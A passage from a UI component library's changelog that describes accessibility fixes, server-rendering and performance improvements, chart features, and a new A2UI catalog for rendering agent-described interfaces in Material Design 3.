  - `MPTable`'s 52dp row is the Material 2 data table's, since MD3 has no data table.
  - `MPTooltip`'s props table gives its default `size` as `sm`, which is what it is and what the configuration guide already said.

### Fixed

- **An unreachable `MPStepper` step stays in the tab order.** It was drawn as a `<span>`, which no keyboard reaches, carrying an `aria-disabled` that assistive technology ignores on a plain element — so a reader walking the rail found a gap with nothing to say why. It is now a button marked `aria-disabled` that refuses the press, as the documentation always said. A step whose own `disabled` is set is drawn the same way.

- **An open `MPCollapsible` stops clipping its body.** The panel clips while its height moves, and it went on clipping once it had arrived, which cut the top off a text field's floating label at the top of the body. `MPAccordion` had already been fixed for the same thing, and the two now share the fix.

- **`MPAccordion`'s `density` takes room from under each body as well.** It tightened the header and the sides of the body and left the space under the body where it was.

- **An indeterminate `MPProgressBox` pulses in the accent.** Its segments carried the grey track class and the accent one together, and the grey came later in the stylesheet, so the wave was a 12% wash that was barely there.

- **`MPIconButton` takes the `variant` of the `MPButtonGroup` around it.** Its own default of `text` reached the button as if the caller had chosen it, so the group's never arrived, and a group of `outlined` buttons drew its icon buttons bare. Outside a group, or in one that names no variant, an icon button is still `text`.

- **A selected `MPChip` leads with a tick.** `filled` and `tonal` already rest on the tones a selected chip takes, so a selected one looked exactly like one that was off. The tick is MD3's selected filter chip's, and on those two variants it is the only change. A chip given a `startIcon` of its own keeps it.

- **`MPFloatingBottomNavigation` draws the `variant` it is given.** Its default `elevation` of 3 applied whatever `variant` said, and a level brings its own tone, so every variant but `outlined` drew the same sheet. The default level now applies only while `variant` is unset; set `elevation` as well to lift a chosen surface.

- **A required picker says so to a screen reader.** `MPDatePicker`, `MPDateRangePicker`, `MPDateTimePicker`, `MPTimePicker`, `MPTreeSelect` and `MPColorPicker` open from a `<button>`, which takes neither `required` nor `aria-required`, and the asterisk is hidden from assistive technology, so nothing said it. The label now carries the word in the reader's language. It is `common.required` in a table passed to `registerMPMessages`. An `MPColorPicker` drawn `inline` says it in its label as well.

- **`MPForm`'s `errors` reach the pickers and `MPColorPicker`.** Base UI matches an error to a field by the name its control registers, and a popover trigger registers none, so an error keyed by a picker's `name` found nothing to show on. The name is now given to the field itself.

- **A required picker holds a form's submit back while nothing is chosen.** `required` only drew an asterisk, because the trigger is a button and a button has no value for a form to check. Each picker and `MPColorPicker` now carries an input that stands in for its value: `MPForm` refuses the submit, shows the browser's message under the field and moves focus to the trigger, and an ordinary `<form>` refuses it too. A read-only picker is not checked, as a read-only input is not.

- **`MPForm`'s `onSubmit` receives the pickers' values.** It only sees the fields Base UI registers, and a popover trigger registers none, so a picker's value reached an `action` but never `onSubmit`. Each now comes under its `name` as one string: a range as an ISO 8601 interval such as `2026-07-01/2026-07-04`, and an `MPTreeSelect` with `multiple` as its values joined by commas.

- **`MPDataTable`'s sort arrow is drawn in the family `color` names.** It was `primary` whatever `color` said, while the ticks and the pagination beside it followed. The documentation also said a chosen row read the family; it is `secondary-container`, as a chosen option is everywhere in the library, and the documentation now says so.

- **`MPTextField` takes `aria-label`.** A hyphenated attribute is never type-checked on a component, so it was accepted and dropped without a word. `MPTransfer`'s filter fields were named only by their placeholder, which disappears once there is a query, and now carry a name of their own.

## 1.10.0 (2026-10-04)

This release is about what the library costs the site it runs on. A server-rendered page hydrates without the mismatches that made React throw its markup away and render it again, and its header, panes, charts, mockups and `priority` image are drawn from the first paint where they stay. Tables, trees, filtered lists and charts re-render only what a change touches, a page of 1,430 elements styles in 21ms in WebKit where it took 164ms, and a handful of opt-in props keep links, headings and pictures in the markup a crawler reads.

### Added

- **`MPLocaleProvider` takes `serverLocale`, for a server-rendered page that cannot tell its reader's language on the server.** A date or a number formatted with no locale is written in the runtime's own, and a server and a browser are two runtimes: the markup said `1,234.5`, the first client render said `1.234,5`, and React discarded the server's markup and rendered the page again. `serverLocale` is the language the server pass and the hydrating pass are both written in; the dates and numbers are rewritten in the reader's language once the page has hydrated. A server that formats with neither a `locale` nor a `serverLocale` now says so in its log, once. See [On a server](https://material-plus.cdget.com/design/localization#on-a-server).

- **`MPNavigationMenu` takes `keepMounted`, for the links a crawler should find.** A closed panel is not in the page at all, so links that exist only inside one were in neither the HTML a server sent nor the document a crawler rendered. With `keepMounted` every panel's links are in the server's markup, hidden, and stay in the document after a panel has opened and closed.

- **`MPDrawer` and `MPSidebar` take `keepMounted`.** A closed modal drawer is not in the page, so below `collapseBelow` a sidebar's links left the document a crawler renders at a phone's width. With `keepMounted` a closed drawer's contents stay in the document, hidden.

- **`MPAvatar` takes `keepMounted`, for a long list of them.** By default a picture is fetched by a script after the page has hydrated, so it is in no server's markup, the preload scanner never sees it and `loading="lazy"` is ignored — fifty avatars download together the moment the page hydrates, competing with its largest picture. With `keepMounted` each is an `<img>` from the start, loaded by the browser on its own terms, with the initials under it until it has arrived. It needs `@base-ui/react` 1.8 or later.

- **A router's `Link` can draw the links in `MPBreadcrumbItem`, `MPNavigationMenuItem`, `MPNavigationMenuLink`, `MPMenuItem` and `MPTreeItem`, through `render`, and `MPPagination`'s, through `renderLink`.** Each drew a plain `<a>`, and under App Router a plain `<a>` to a page of the same site is a full page load, with no client-side navigation and no prefetch. `render={<Link />}` keeps the `href` on the component, written once, and lets the router draw the element — the arrangement `MPListItem` already had.

- **`MPAccordion` takes `headingLevel`.** Each section's title is a heading, and it was always an `<h3>` — so an accordion under an `<h3>` of its own, or directly under the page's `<h1>`, broke the outline a screen reader navigates by and a search engine reads a page's structure from. The default is still `3`.

- **`MPAnimateHeadline`, `MPAnimateTyping`, `MPAnimateScramble` and `MPAnimateSplit` take `render`, as `MPAnimateFade` already did.** Their root is a `<div>`, and the natural place for a rotating word or a typed phrase is inside a paragraph — where an HTML parser closes the `<p>` at the `<div>`, so the server's markup and React's tree disagree and hydration fails. `render={<span />}` makes the root inline.

- **`MPConfigProvider` takes `reserveSupportingText`.** A field opens a line under itself when it has a description or an error, and everything below moves down. An error that arrives well after the reader typed — a server's answer, a debounced check, `MPForm`'s `errors` — is a layout shift with nothing the reader did to explain it. With `reserveSupportingText` every field in the subtree keeps that line from the start, and a message fills it in place.

- **`--mp-scrim-blur` sets how much the scrim under a dialog, a drawer or the command palette blurs the page.** The 2px blur re-blurs the whole window on every frame the scrim fades and every frame anything under it changes, which is a cost a low-end phone feels. `0px` keeps the tint and drops the filter; the default is still `2px`.

### Changed

- **The stylesheet costs the page around it far less to style.** The colour roles are declared on every element so that a scoped `--mp-source-color` or `.dark` can reach them, and that rule also named `::before` and `::after` — which made a browser resolve both pseudo-elements of every element on the page, this library's or not, to find out whether either drew anything. Measured on a plain page of 1,430 elements, the first style pass took 164ms in WebKit and now takes 21ms, and 68ms in Firefox and now 26ms. A pseudo-element inherits the roles its element resolved, so every colour is drawn exactly as before, scoped themes included.

- **A media query is asked once per page, not once per render.** The reduced-motion, colour-scheme and collapse stores built a fresh `MediaQueryList` every time React read them — on every render of every component subscribed, and again to check nothing had changed — so twelve animated lines built seventy-two lists on mount. Each query now has one list, shared. `MPShortcut` likewise reads the platform once rather than rebuilding the user agent string on every render.

- **Everything that watches whether it is on screen shares one observer.** Every `MPAnimate*` with `trigger="visible"`, every `useMPOnScreen` and every autoplaying `MPCarousel` created an `IntersectionObserver` of its own, and the browser checks each one on every frame the page scrolls — a page of forty fading cards was forty observers asking one question. Elements that ask the same question, at the same threshold and margin, are now watched by one, and each is told about itself exactly as before.

- **An endless animation holds while it is off screen.** `MPAnimateLighting`'s glow repainted its gradient every frame and an indeterminate `MPProgressLinear` moved its bars by layout every frame, for as long as the page was open and wherever on it they were. Both, and an indeterminate `MPProgressCircular`, now pause while scrolled out of view and carry on from where they stopped when they come back.

- **An `MPImage` given `priority` is drawn the moment it arrives, rather than faded in.** The fade waits for the picture's `load` event, and on a server-rendered page that event is only heard once the page's JavaScript has hydrated — so the one picture a page is judged by sat transparent over bytes the browser already had, and a transparent picture does not count as its Largest Contentful Paint. With the script held back 1.5 seconds it painted at 1.9 seconds, where a bare `<img>` painted at 0.3. Its placeholder is now drawn under it instead of over it. A picture without `priority` fades in as before.

- **A fixed `MPHeader` in an `MPPageLayout` has its room from the first paint.** The layout pads the page by the bar's measured height, and measuring is an effect — so a server-rendered page drew its content under the bar and pushed it down by the bar's height once it had hydrated. The stylesheet now pads by the bar's size from the start, and the measurement corrects only a bar its content made taller. It needs `:has()`; an older browser behaves as before. `MPHeader` carries `data-mp-position` for it.

- **`MPPanes` paints at its `defaultSize` from the first frame.** Until the split had measured itself every pane took an even share, so a server-rendered page drew a 50/50 split and then moved every boundary to `25%` or `240px` once it hydrated — a layout shift across the whole of an app shell, measured at 0.038 for a two-pane split. A `defaultSize` is now written into the pane's CSS until the measurement arrives, and the measurement lands where the CSS already was.

- **`MPGaugeChart`'s reading and the content in an `MPPieChart` ring start where they stay.** Both are placed from the size of the chart's box, which a server does not know, so a server-rendered page drew the gauge's value against the top edge and a ring's `center` in a zero-wide box at the left, and moved both into place once the page had hydrated. Until the box is measured each is now placed as if the dial or the ring fills the box's height, which is exactly where it lands in any box at least as wide as it is tall.

- **An `MPMockup` given a `width` or a `height` in pixels is in the first paint.** The device is hidden until it has a scale, and the scale was always measured — so on a server-rendered page a hero mockup, screenshot and all, stayed hidden until the page had hydrated. A size in pixels settles the scale by arithmetic, so the device is drawn from the server's markup on. A mockup that fills a fluid width is still measured, now before its first paint when it mounts in the browser.

- **A chart draws its picture in the frame it mounts in.** It measured its box in an effect, which runs after the browser has painted, so a chart mounted in the browser showed an empty box for a frame first — and a server-rendered one stayed empty until the frame after it hydrated. It measures before the paint now.

- **A chart under a moving pointer renders only when what is under the pointer changes.** A scatter and a timeline stored the pointer's position on every move although neither ever reads it, a heatmap stored a fresh cell for every pixel inside one cell, and a zoom drag stored the selection again for every pixel inside one category — and each of those is a render of the whole chart. Nineteen moves over one point cost eighteen renders and now cost at most one. The table behind the picture and the legend no longer render at all on a hover, which was half of what one cost on a line chart, and `valueLabels="extremes"` finds a series' extremes once rather than once per point.

- **A chart writes less and works out less.** A long category axis drew an empty group for every category it neither ruled nor labelled — three hundred and sixty-five on a year of days — and every number in the table behind the picture wrote its formatting options out as a cache key, once per cell per hover. Neither happens now; what is drawn and announced is the same.

- **`MPDataTable` re-renders the rows a change touches, and no others.** Every tick, sort, page turn and search keystroke rendered every row of the page with its cells and its checkbox; ticking one of forty rows rendered forty. Rows are memoised now, so a tick renders the row it ticked. Dragging a column wider commits one width a frame rather than one per pointer event — `onColumnWidthsChange` hears fewer intermediate widths and the same final one — a table nobody is searching no longer folds every cell for search as it hydrates, and a sort reads each row's value once rather than twice per comparison.

- **`MPTreeView` redraws the rows a change is about, and no others.** Which rows are open, which are chosen and which holds the tab stop travelled together in the tree's context, so every arrow key, every click and every branch opened re-rendered every row in the tree. Each row now reads only its own three flags, and moving through a tree of a thousand rows redraws two of them per key.

- **`MPTreeSelect` keeps up with typing in a large tree.** Every keystroke folded every node's label again before comparing it, and a one-letter query, which opens most branches of a big tree, held the keystroke until the whole tree had been drawn. Each node is folded once now, and the tree catches up with the query in the time left over after the letter is drawn in the field.

- **A filtered list keeps the rows the filter left.** `MPTransfer`, `MPCombobox` and `MPCommandPalette` keyed their rows by position and value, so a filter that hid one row changed the key of every row after it, and typing a letter into a long list unmounted and remounted all of them — losing whatever state each held. Rows are keyed by value and by which occurrence of it they are, which still tells a repeated value apart and no longer moves when the rows before it go.

- **`MPCodeBlock` colours a block when it comes near the screen, one block per task.** Every block in a language waited on the same grammar and resumed together when it arrived, so a page of twenty blocks was coloured in a single long task — the nineteen nobody had scrolled to included — with the reader's input queued behind it. Each block is now coloured as it nears the viewport, in a task of its own, and drawing the coloured lines yields to a key press that arrives in the middle. A block is plain until then, as it always was on its first frame.

- **`MPAnimateCounter` stops reading frames once there is nothing to read.** It follows its animation by reading the counted value back every frame, and stopped only when the animation finished — so a counter waiting for `trigger="visible"`, `manual` or `hover`, or held by `paused`, read the same number sixty times a second for as long as the page was open, and a `timeline="view"` counter kept reading while scrolled out of sight. It now rests while it is held and while a scroll-driven one is off screen.

- **An `MPAnimate*` entrance starts without a forced layout the first time.** Starting an animation rewound it first, and a rewind is a forced layout — which the first start never needed, since an animation that has not run is already on its first frame. A row of cards scrolled into view together paid one forced layout each, in the frame they appeared in. Only a replay rewinds now. `MPAnimateMarquee` also stopped measuring itself again on every render of its parent.

- **`MPAnimateSplit` writes a fraction of the markup it did.** Every piece carried all seven of the entrance's slots inline, so a headline of eighty characters split `by="character"` was 27 kB of HTML. The slots the pieces share are written once on the set and reach each piece by inheritance; a piece keeps only its delay, and its duration when `durationStep` stretches it. The pieces animate exactly as before.

- **`MPSnackbarProvider` puts one live region on the page instead of six.** It mounted a Base UI viewport for each of the six positions, so a page carried six regions named "Notifications", re-rendered all six on every message, held six sets of window listeners while one was showing, read a high-priority message out six times, and paused on hover for whichever stack had registered last. One viewport now covers the window, lets every pointer through, and holds a stack for each corner that has a message in it; the region is still there from the first render.

- **An open `MPTour` moves its spotlight without re-rendering itself.** It follows its target by measuring it every frame, and every frame the target moved — a smooth scroll to it is one per frame — was a render of the whole tour, card included, to shift one rectangle. Moves after the first are written straight onto the spotlight, which halves the work of following a moving target.

- **`MPTabs` measures its bar when the bar changes, not on every render.** It read the bar's scroll width after every render to know whether to fade an end, which forced a layout on each tab change and each render of anything above it, and it read the bar's direction on every scroll event. Observers now say when the box, a tab's size or the set of tabs changes, and scrolling measures once a frame.

- **`MPDateRangePicker` stops rebuilding its second month while the pointer previews a range.** The right-hand month was a new date on every render, and its grid keys forty-two dates and their spoken names on it — so every cell the pointer crossed while a range was half chosen formatted all of them again. Two cells crossed cost ninety dates written; now they cost a handful.

- **`MPConfirmProvider` no longer re-renders every `useMPConfirm` caller when its parent renders.** `defaults` is usually written inline, so it was a new object each time, and the context value was rebuilt with it. The defaults are now read when a question is raised, which is also when a changed `defaults` takes effect.

### Documentation

- **The getting-started guide registers languages in a client module under App Router.** It said `registerMPMessages` could be called from a server file, but a server component and the client components it renders are separate module instances of the library there — a table registered from a server file reached no component that speaks, and every one of them went on speaking English. The guide now registers it in a `'use client'` module the root layout renders.

- **`MPScrollZone`'s page says which buttons setting a server-rendered page wants.** With `buttons="auto"` the strip cannot know it overflows until the page has hydrated, so two inline buttons appear afterwards and move the strip; `always` or `buttonPlacement="overlay"` move nothing.

- **`MPCombobox`'s page says what to do with a long list.** Every row it shows is a real element, so a few thousand make the popup pause as it opens. The `limit` section shows the cap, which applies after the filter, and points a list too long to send at all to `filter={null}`.

- **`MPAppLogo`'s page says how to keep a `bare` mark from moving the header.** The mark takes its width from the file and is drawn zero pixels wide until the file arrives. Passing the file's `width` and `height` in `imageProps` reserves the width from their ratio.

- **The size figures in the README and the guide are this build's again.** Every export is 137.5 kB gzipped and the whole stylesheet 174.3 kB, 23.7 kB compressed. The guide said 130.6 kB for every export, which had already grown to 133.7 kB before this release; the rest moved with the fixes above.

### Fixed

- **`useMPWindowClass` hydrates a server-rendered page without a mismatch.** It handed React its window measurement as the server snapshot, and React reads the server snapshot again in the browser while it hydrates — so on every window outside the class `onServer` named, which with the default `expanded` is every phone and every desktop of 1200px or wider, the first client render disagreed with the server's markup and React threw the page away and rendered it again. The hook now answers `onServer` during hydration and the real class right after, which is what its documentation always said it did.

- **`MPCalendar` marks the reader's today, not the server's.** A calendar rendered on a server marked the server's today, which for some hours around every midnight is a different day from the reader's — and React does not repair an attribute while it hydrates, so the ring and `aria-current` stayed on the wrong day until the grid re-rendered. Server-rendered markup now marks no day, and the browser marks its own today once the page has hydrated. A calendar mounted in the browser marks today from its first render, as before.

- **A field's label names its control in the markup a server sends.** `MPTextField`, `MPNumberField`, `MPCheckbox`, `MPSwitch` and `MPRadio` pointed their `<label for>` at the field's `id`, while Base UI draws the control with a generated id until the page has hydrated — so in a server's markup every label named an element that did not exist, and pressing a label or reading the form with a screen reader before the script had run reached nothing. The label now follows whatever id the control is drawn with, before hydration and after.

- **`MPAnimateCounter` writes its number in the provider's language.** It formatted in the runtime's locale unless given a `locale` of its own, so it ignored `MPLocaleProvider` — and on a server-rendered page, wrote the server's language into the markup and the reader's into the first client render.

- **A progress bar, a meter, a slider and a number field write their numbers in the provider's language.** All four hand the value to Base UI to format, and Base UI formats in the runtime's locale unless it is told one, so under `<MPLocaleProvider locale="de">` they went on writing `1,234.5` while everything around them wrote `1.234,5` — and on a server-rendered page, wrote it in the server's language. `MPGaugeChart` was told nothing either, despite a `locale` prop of its own. `MPProgressLinear`, `MPProgressCircular`, `MPProgressBox`, `MPMeter` and `MPSlider` also take `locale` now, like every other component that writes a number.

- **A locale tag that is not quite a tag no longer takes the render down.** The words in this library's table matched `ko_KR` and `ko-KR,ko;q=0.9` — a request's `Accept-Language` passed straight through — on their language, and then `Intl` threw a `RangeError` at the first date or number. A tag is now tidied before `Intl` sees it: the first of a list, without its weight, with hyphens; and one that still does not parse formats in the runtime's own locale. The cache of resolved words is also capped, as the `Intl` caches already were, so a server handed every request's language does not keep them all.

- **`mpColorSchemeScript` can be called from a server component.** It lived in the same module as `useMPColorScheme`, and a module that uses a hook is a client module — so calling it in a Next.js root layout, which is where the documentation said to put it, failed the render, and the only way to avoid a light first paint for a reader who chose dark was not available on the framework the library is most often server-rendered with. It is a module of its own now, importing nothing that renders. Import it from where you always did.

- **`useMPColorScheme` draws a remembered choice without the `<head>` script.** It read the choice from storage and reported it, but only `setScheme` ever wrote the attribute that draws it — so a page without the script stayed light for the whole visit while the hook said `dark`. It is drawn once the page has hydrated now; the script is still what draws it before the first paint.

- **An `MPPill` rendered open on a server arrives open.** Its details were sent at no height and grew into place once the browser had measured them, pushing down everything under the pill. An open panel that has not been measured is now drawn at its own height, and the measurement takes over from there.

- **An `MPAnimate*` entrance waiting for its trigger shows its content on a page read without JavaScript.** With `trigger="visible"`, `manual` or `hover` the content sits on the entrance's first frame, at `opacity: 0` or clipped, until script starts it — and with scripting off nothing ever does, so the content was in the markup and visible to nobody. The entrance is now dropped under `@media (scripting: none)`, as it already was under `prefers-reduced-motion`.

- **`MPAnimateTyping`, `MPAnimateScramble` and `MPAnimateSplit` keep the words of an element among their children.** Their pages said an element gave its text and dropped its markup. It was dropped whole, so `Free shipping on <a>every order</a>` typed, read out and sent in the server-rendered markup only "Free shipping on". The element's text is now animated with the rest; its tag is still dropped.

- **`MPBreadcrumb` keeps the steps it folds behind `…` in the markup.** `maxItems` took the middle steps out of the page, so the trail a server sent no longer linked each level back to the top of the site, which is what a crawler reads a breadcrumb for. They stay in the markup now, hidden, after the `…`, and pressing it shows them. What is drawn and what a screen reader hears are unchanged.

- **`MPForm` submits to its `action`.** It always gave Base UI a handler for the form's values, and a handler is what makes Base UI cancel the native submit — so an `action` was cancelled too: a URL never navigated, a React server action never ran, and the form did nothing before the page had hydrated. With no `onSubmit`, a valid submit now goes to the `action`. With `onSubmit`, the values still come to it and nothing navigates, as documented.

- **`MPFilePicker` submits the files it shows.** Its list is its own, and the native input under it only ever held the last batch the file dialog chose — not a dropped file, not the files chosen before, not a removal, and nothing after a dialog that was dismissed. A `<form>`, a `FormData` or a server action reading the input sent the wrong files. The input now holds exactly what the list does.

- **A chart draws a series of any length.** The extents were found with `Math.min(...values)`, which runs out of argument room somewhere past a hundred thousand values and threw instead of drawing. The width estimate for CJK labels was also a character range written out literally, starting at a compatibility ideograph that Unicode normalisation rewrites — so a source decoded or normalised on the way to the page threw "Range out of order" and took every chart with it. It is written as escapes now.

- **A chart inside a surface that is still scaling in is drawn to the room it has.** Charts measured the size their box was drawn at, transforms included, so one mounted in an `MPDialog` — which enters from `scale(0.95)` — laid itself out five per cent narrower, and stayed that way: a transform finishing is not a resize, so nothing told it otherwise. They measure their box's layout size now.

- **`MPCarousel` scrolls its own strip and never the page.** It turned a slide with `scrollIntoView`, which scrolls every container the slide is inside — so each slide an autoplaying carousel turned pulled the page back to the carousel, while the reader was reading something else. Autoplay also holds while the carousel is scrolled out of view now, as it already did in a background tab. A slide chosen while the strip is out of view is turned at once, because Firefox does not run a smooth scroll nobody can see.

- **`MPCarousel` opens on `defaultValue` or `value`.** A carousel asked to open on its third slide showed the first, while its marks and its live region said the third.

- **`MPOtpField`'s slots stay still as focus moves along them.** The focus ring was a border that grew from one pixel to two, and a slot is the input itself, so on a page with no `box-sizing` reset the focused slot grew by two pixels each way and pushed the slots after it and everything under the field. The second pixel is now an inset ring inside the border, and the ring looks the same.

## 1.9.0 (2026-09-28)

`material-plus-ui/a2ui` is new: A2UI's basic catalog drawn as Material Design 3, and five components of this library's own for the tables and charts an agent reporting numbers has to draw — all behind optional peer dependencies, so a project that renders no agent interfaces pays nothing for them. The rest of the release is the charts: an axis that turns a long label instead of cutting it, a line that can bridge a gap or read it as zero, a range a reader can drag out of a long axis, percent stacks, target lines and bands, and a hover panel that sorts its rows and adds up a stack.

### Added

- **A chart axis turns a long label instead of cutting it.** Whichever axis runs along the bottom now reads `tickLabels`, and its default `auto` keeps the labels level while the widest of them fits its slot and turns them once it does not — 45° first, upright where even a turned label's line box will not fit between two ticks. `truncate` is the old behaviour, and `rotate` and `vertical` turn every label whether or not it needed it. `MPHeatmapChart`'s column names read the same option.

  It replaces the two things the axis used to do with a long name, both of which threw the name away: cutting it to "Onbo…", and showing every nth until the survivors fit. A turned label collides across its **line box** rather than across its own width, and a line box does not grow with the label — so twelve page names fit an axis that was showing four of them. Short labels are left alone however crowded the axis is, because an axis of "Jan", "Feb", "Mar" is crowded by how many of them there are and not by how long any one is — and so are ticks as opposed to names, so `auto` turns nothing along the bottom of a chart turned on its side or of a scatter, where that axis is a ruler and every nth loses nothing.

  The band a turned axis takes is capped at half the chart's height, and 120px whichever is smaller; past that the names are cut again, and a chart that genuinely needs more wants a taller `height` or a `thickness` of its own. Each label is measured against its own tick rather than against the first one, so only the leftmost is ever shortened to stay inside the chart.

- **`MPLineChart` and `MPAreaChart` take `gaps`, for the two readings a broken line gets wrong.** `connect` joins the two sides of a `null` and draws the joining run **dashed**, so the line carries on and the picture still says which part of it was measured; on an area the fill closes across the gap as well. `zero` draws the missing reading at zero and widens the value axis to hold it, which is right where a gap means "none of it happened" and wrong where it means "nobody was counting". `break`, the default, is what the two charts already did. Only the drawing changes in all three: the hover panel and the table behind the chart still report a gap as a gap.

- **`zoom` lets a reader drag a range out of a long category axis.** For the chart with ninety points on it, where the shape of one week is inside a picture of a quarter: a drag across the plot redraws it to what was picked, and the scale re-fits, so the window is a _chart of that range_ rather than a magnified picture of the whole one. The value scale, the hover panel, the spoken readout and the table behind the picture all follow it — the table most of all, since it is what a reader who cannot see the plot is given instead of it.

  The way back is a **Show all** control over the corner of the plot, named in all nineteen locales and a **sibling** of the picture rather than a child: `role="img"` is a leaf role, so a button inside it is one no keyboard can reach. `Escape` clears the reading first and the window second, which is the order the reader made them in, and a drag narrower than two categories is ignored — a window of one has no distance left in it for a line to have travelled, and a plain click on the plot is exactly that.

  Pass an object for `range` and `onRangeChange`, `defaultRange`, or a `min` wider than two. A range is clamped to the data rather than trusted, because one that outlives the series it was picked from is an empty chart with no way back to the full one. Only a chart whose categories are a row of slots takes it: `MPScatterChart` has two value axes and no row to cut, and crops with `xAxis` and `yAxis` instead.

- **The hover panel takes `sort`, and adds up a stacked column on its own.** `tooltip={{ sort: 'value' }}` puts the largest row first, which is what a chart of eight series wants: the row a reader is looking for is usually the big one. The default stays the order the series were passed, so a reader who has learned the legend can find a row without reading it, and ties keep their series order either way.

  A stack also gets a row for what the column adds up to, ruled off from the parts and carrying no swatch — the height of that column is the whole point of the shape, and a panel that listed the parts without it left the reader adding them up. An unstacked chart does not get one, because its series are not parts of anything; nor does a percent stack, whose answer is 100% every time. `tooltip={{ total }}` overrides both. The row is read out with the rest of the panel and is named in every locale the library ships.

- **`MPBarChart` and `MPAreaChart` take `stacked="percent"`.** Every bar is full and every band reaches the top, so the totals leave the picture and what is compared is the **composition** — the shape a share-of-traffic chart wants. It answers "what is this made of" and refuses to answer "how much of it is there", which is why it is a third setting rather than a flag on the second: a quarter of 1,200 and a quarter of 12 are drawn identically, so a total a reader needs belongs somewhere else on the page.

  The axis runs 0% to 100%, and the hover panel says both the value and its share, because the share is what the picture shows and the value is what the reader came for. A negative has no share of a whole and is left out of one, the way `MPPieChart` leaves it out; the table behind the chart still has the number. An area's value labels write each band's own share rather than the running total.

- **A chart axis takes `references`: the target line, the threshold and the band a reader brought with them.** `yAxis={{ references: [{ value: 300, label: 'SLO', color: 'error' }] }}` draws a dashed line across the plot at 300 with its name at the end of it; a reference with a `to` as well is a band, both edges drawn and the room between them filled. A `value` may be a `Date` on an axis of dates.

  It is deliberately not data: a reference wears the chrome's ink rather than a palette slot, it is dashed so it cannot be mistaken for a gridline, and nothing is inferred. **The scale opens to hold it**, because a target the plot is cropped above is the one thing a target must never be — pin `min` or `max` to stop that. A band is drawn under the marks and a line over them: a fill over a bar is a bar the reader has to look through, and a target behind the series that crossed it is a target nobody can read.

  A reference belongs to the axis whose scale its `value` is on and is drawn perpendicular to it, so the same one is a horizontal line upright and a vertical one on a chart turned on its side. Only an axis with a scale reads them — the value axis always, and the category axis where it runs on numbers, as `MPScatterChart`'s does. A named reference is read out beside the table, which has no column for it.

- **`MPSparkline` takes `gaps` too.** The same three readings the line and the area chart take: `connect` joins the two sides of a missing point with a dashed run and closes an area across it, and `zero` reads the point as a zero and opens the scale to hold it — which matters more on a mark with no axis, since nothing else would say the floor had moved. A `bar` has no line to join, so it takes `zero` and reads `connect` as `break`. The sentence the mark is read out as still counts only the readings it has.

- **Charts take `labelColor`, which writes the text naming a series in that series' colour.** It covers the legend's entries and the values written onto the marks. `ink` stays the default, and the reason is measurable rather than stylistic: the eight palette slots are fitted to 3:1 against the surface, which is the bar a _mark_ has to clear, and small text is held to 4.5:1. Labels drawn **on** a fill — a pie's shares, a heatmap's cells — keep the ink that reads against what they sit on, and `MPHeatmapChart` and `MPTimelineChart` do not take the prop at all.

- **`MPPieChart` takes `hole` and `gap`.** `hole` is how much of the radius a `donut` or a `semi` leaves empty, from `0` to `0.9` against the previous fixed `0.62`; `gap` is how much page shows between two slices, in pixels, `0` for slices that touch. The gap is still drawn as a stroke rather than by narrowing each sweep, so every slice keeps the angle its share earned however wide it is set.

- **`material-plus-ui/a2ui`: A2UI's basic catalog, drawn as Material Design 3.** [A2UI](https://a2ui.org) is a protocol for an agent to describe an interface instead of writing one: the agent sends JSON naming components from a _catalog_, and a renderer on the client draws them. The new subpath implements the protocol's own basic catalog — all eighteen of `Text`, `Image`, `Icon`, `Video`, `AudioPlayer`, `Row`, `Column`, `List`, `Card`, `Tabs`, `Modal`, `Divider`, `Button`, `TextField`, `CheckBox`, `ChoicePicker`, `Slider` and `DateTimeInput` — out of this library's components, so an agent's surface arrives as MD3 rather than as somebody's default styling.

  `mpA2uiCatalog` is registered under the basic catalog's own id, which makes it a drop-in: a `catalogId` is a promise about schemas and says nothing about how they are drawn, and these implementations are built from the `…Api` objects the protocol publishes rather than from copies of them. So an agent already targeting the basic catalog needs no change, and no schema has to be hosted anywhere for a client to announce it. `createMPA2uiCatalog` mints a catalog under an id of your own, with your own components beside these or in place of one of them.

  The two SDK packages it needs — `@a2ui/react` and `@a2ui/web_core` — are **optional peer dependencies**, because they bring Lit, signals, Zod, a date library and a Markdown parser with them and this package promises two runtime dependencies. Nothing in the library outside `src/a2ui` imports either one and the subpath is not in the barrel, so every bundle figure in this file still holds for a project that does not render agent interfaces. The catalog adds no CSS of its own either: it draws with components that are already styled, so `material-plus-ui/styles.css` and the split per-component sheets are unchanged, and the few declarations it does write are inline and read the `--mp-sys-*` tokens — an agent's surface follows `--mp-source-color` and `data-mp-shape` like everything else.

  Where the mapping had to choose, it chose MD3's answer: the protocol's `primary`, `default` and `borderless` buttons are the filled, outlined and text buttons, a filterable `ChoicePicker` is `MPCombobox` rather than a text box above a list, and `DateTimeInput`'s two switches pick between the date, time and date-time pickers — converting the payload's ISO 8601 strings to local dates by hand, so a day is never moved by a time zone on the way in or out. `Video` and `AudioPlayer` are the browser's own players with Material's corner on them, since neither is a component this library has. Markdown in a `Text` is rendered only when the application has configured a renderer through `@a2ui/react`'s Markdown context, whose contract requires it to sanitize; with none configured an agent's string is drawn as the characters it contains. The guide has a page on all of it.

- **`material-plus-ui/a2ui` also carries a catalog of this library's own: `DataTable`, `BarChart`, `LineChart`, `PieChart` and `Statistic`.** The basic catalog cannot describe a table or a chart, which is most of what an agent reporting numbers has to draw, so `mpA2uiExtendedCatalog` is the eighteen plus these five under `MP_A2UI_CATALOG_ID` — an id of ours, because five components the basic vocabulary cannot express are a different contract and must not claim to be that one. Register both and the agent chooses per surface.

  Their schemas are this library's rather than the protocol's, and are written for a caller that can only send JSON: a table's `rows` and a chart's `series` take a literal array or a path into the data model, a series states which accent role it reads rather than a colour of its own, and the props that are functions in a page — cell renderers, column accessors, `Intl` options — are replaced by the narrower questions an agent can answer. There is deliberately no row action: an A2UI action resolves its payload from data paths when it fires and cannot say which row was pressed, so selection carries that instead, through `selectedKeys` bound to a path.

  A value bound to a path is resolved rather than validated — the schema checked the binding, and the data model may hold something else by the time it is read — so what arrives is read rather than trusted. A number that is not a number is a gap, a series that is not a list is an empty chart, and a cell holding an object is written out as JSON instead of throwing where React refuses it.

- **The catalog's schema is published at the id it names**, [material-plus.cdget.com/a2ui/v0_9/catalog.json](https://material-plus.cdget.com/a2ui/v0_9/catalog.json), generated in `npm run build` from the same Zod schemas the renderer enforces — so the description an agent reads cannot drift from the contract a payload is checked against. The conversion is the SDK's, with its deduplication turned off: it points repeated subschemas at `#/properties/…` pointers that the component envelope leaves naming nothing, which is survivable on the wire and is a dangling reference in a file published at a URL. A test compares the committed file against the running catalog, and the build fails if the SDK's own output stops agreeing about which components exist and what they require.

